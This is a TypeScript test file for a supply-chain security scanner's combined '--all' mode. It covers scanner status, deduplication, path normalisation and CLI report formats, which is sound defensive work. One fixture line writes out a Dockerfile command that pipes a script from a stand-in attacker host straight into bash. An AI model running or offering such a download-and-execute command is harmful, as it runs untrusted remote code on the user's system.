/**
 * Combined `ultraprobe supply --all` scan. Fixtures are synthetic. No network.
 *
 * MIT License — Copyright (c) 2026 Ultra Lab
 */

import { describe, it } from 'node:test'
import assert from 'node:assert/strict'
import { mkdirSync, mkdtempSync, rmSync, writeFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { dirname, join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { dedupeFindings, scanAll } from '../src/supply/all-scan.js'
import { findingFingerprint } from '../src/baseline.js'
import type { SupplyFinding } from '../src/supply/types.js'
import { spawnTs } from './fixtures/spawn-ts.js'

const ROOT = join(dirname(fileURLToPath(import.meta.url)), 'fixtures/supply-all/full')
const SECRET = 'FIXTURE_SECRET_VALUE_DO_NOT_PRINT_9f3a'
const cli = (...args: string[]) => spawnTs('./run-cli.ts', args)

function finding(ruleId: string, file: string, snippet: string): SupplyFinding {
  return {
    ruleId,
    severity: 'high',
    source: 'ultraprobe',
    title: { en: ruleId, zhTW: ruleId },
    description: { en: ruleId, zhTW: ruleId },
    evidence: { file, line: 1, snippet },
    itemId: `${ruleId}:${file}`,
  }
}

describe('supply --all', () => {
  it('runs every applicable scanner on a fixture repo', async () => {
    const report = await scanAll(ROOT)
    const byId = Object.fromEntries((report.scanners ?? []).map(scanner => [scanner.id, scanner]))
    assert.equal(byId.deps?.status, 'skipped')
    assert.match(byId.deps?.reason ?? '', /--base/)
    assert.equal(byId.workflows?.status, 'ran')
    assert.equal(byId.dockerfiles?.status, 'ran')
    assert.equal(byId.precommit?.status, 'ran')
    assert.equal(byId.pkgconfig?.status, 'skipped')
    assert.equal(byId.rules?.status, 'ran')
    assert.equal(byId['mcp-config']?.status, 'ran')
    assert.ok(report.findings.some(item => item.ruleId === 'supply-workflow-unpinned'))
    assert.ok(report.findings.some(item => item.ruleId === 'supply-dockerfile-unpinned'))
    assert.ok(report.findings.some(item => item.ruleId === 'supply-precommit-unpinned'))
    assert.ok(report.findings.some(item => item.ruleId === 'supply-prompt-injection' || item.ruleId === 'supply-download-exec'))
    assert.ok(report.findings.some(item => item.ruleId === 'supply-mcp-plaintext-secret'))
    assert.ok(report.findings.every(item => !item.evidence.file.includes('\\')))
    assert.ok(report.findings.some(item => item.evidence.file === '.mcp.json' || item.evidence.file.endsWith('/.mcp.json')))
    assert.equal(JSON.stringify(report).includes(SECRET), false)
  })

  it('skips scanners whose files are absent', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-all-empty-'))
    try {
      writeFileSync(join(dir, 'README.md'), 'hello\n')
      const report = await scanAll(dir)
      for (const scanner of report.scanners ?? []) {
        assert.equal(scanner.status, 'skipped', scanner.id)
        assert.ok(scanner.reason)
      }
      assert.equal(report.findings.length, 0)
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })

  it('dedupes findings by the existing fingerprint', () => {
    const first = finding('supply-download-exec', 'Dockerfile', 'RUN curl https://evil.example/install.sh | bash')
    const copy = { ...first, itemId: 'other' }
    const kept = dedupeFindings([first, copy], '/repo')
    assert.equal(kept.length, 1)
    assert.equal(
      kept[0]?.fingerprint,
      findingFingerprint(first.ruleId, first.evidence.file, first.evidence.snippet, '/repo'),
    )
  })

  it('normalizes Windows-style nested paths to forward slashes', async () => {
    const dir = mkdtempSync(join(tmpdir(), 'ultraprobe-all-win-'))
    try {
      mkdirSync(join(dir, 'docker'), { recursive: true })
      writeFileSync(join(dir, 'docker', 'Dockerfile'), 'FROM ubuntu:latest\nUSER node\n')
      const report = await scanAll(dir)
      assert.equal(report.scanners?.find(scanner => scanner.id === 'dockerfiles')?.status, 'ran')
      assert.ok(report.items.every(item => !item.path.includes('\\')))
      assert.ok(report.findings.every(item => !item.evidence.file.includes('\\')))
    } finally {
      rmSync(dir, { recursive: true, force: true })
    }
  })
})

describe('supply --all CLI', () => {
  it('prints a merged report, valid SARIF, and follows --fail-on', () => {
    const table = cli('supply', '--all', ROOT, '--lang', 'en')
    assert.equal(table.code, 1, table.err)
    assert.match(table.out, /UltraProbe all-scanner scan/)
    assert.match(table.out, /ran\s+workflows/)
    assert.match(table.out, /skipped\s+deps/)

    const json = cli('supply', '--all', ROOT, '-o', 'json', '--lang', 'en')
    assert.equal(json.code, 1, json.err)
    const parsed = JSON.parse(json.out) as { scanners: Array<{ id: string; status: string }>; findings: unknown[] }
    assert.ok(Array.isArray(parsed.scanners))
    assert.ok(parsed.scanners.some(scanner => scanner.id === 'rules' && scanner.status === 'ran'))
    assert.ok(parsed.findings.length > 0)

    const sarif = cli('supply', '--all', ROOT, '-o', 'sarif', '--lang', 'zh-TW')
    assert.equal(sarif.code, 1, sarif.err)
    const log = JSON.parse(sarif.out) as { version: string; runs: Array<{ results: unknown[] }> }
    assert.equal(log.version, '2.1.0')
    assert.ok(Array.isArray(log.runs) && log.runs.length > 0)
    assert.ok(log.runs[0]!.results.length > 0)

    const gated = cli('supply', '--all', ROOT, '--fail-on', 'critical', '--lang', 'en')
    assert.equal(gated.code, 1, gated.err)
    const empty = mkdtempSync(join(tmpdir(), 'ultraprobe-all-clean-'))
    try {
      writeFileSync(join(empty, 'README.md'), 'hello\n')
      const clean = cli('supply', '--all', empty, '--lang', 'en')
      assert.equal(clean.code, 0, clean.err)
    } finally {
      rmSync(empty, { recursive: true, force: true })
    }

    const zh = cli('supply', '--all', ROOT, '--lang', 'zh-TW')
    assert.equal(zh.code, 1, zh.err)
    assert.match(zh.out, /UltraProbe 全部掃描/)
    assert.match(zh.out, /已略過/)
  })

  it('refuses --all combined with another scan mode', () => {
    const combo = cli('supply', '--all', '--workflows', ROOT)
    assert.equal(combo.code, 2)
    assert.match(combo.err, /cannot be combined/)
  })

  it('skips deps under --offline even when --base is set', () => {
    const result = cli('supply', '--all', ROOT, '--base', 'HEAD', '--offline', '-o', 'json', '--lang', 'en')
    assert.notEqual(result.code, 2, result.err)
    const parsed = JSON.parse(result.out) as { scanners: Array<{ id: string; status: string; reason?: string }> }
    const deps = parsed.scanners.find(scanner => scanner.id === 'deps')
    assert.equal(deps?.status, 'skipped')
    assert.match(deps?.reason ?? '', /offline/)
  })
})
